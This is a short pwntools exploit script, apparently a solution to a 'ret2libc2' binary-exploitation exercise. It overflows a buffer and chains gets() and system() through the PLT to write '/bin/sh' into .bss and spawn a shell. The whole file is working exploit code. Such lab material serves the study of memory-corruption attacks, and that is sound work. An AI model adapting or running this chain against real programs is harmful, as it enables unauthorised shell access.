#!/usr/bin/env python3
"""ret2libc2: write '/bin/sh' into .bss with gets(), then call system()."""

from pwn import p32
from common import prove, start

e, p = start("ret2libc2")
pop_ebx = 0x0804901E            # pop ebx ; ret (from _init)
bss = e.symbols["bss"]
payload = b"A" * 76
payload += p32(e.plt["gets"]) + p32(pop_ebx) + p32(bss)
payload += p32(e.plt["system"]) + p32(0xDEADBEEF) + p32(bss)
p.sendline(payload)
p.sendline(b"/bin/sh")
prove(p)
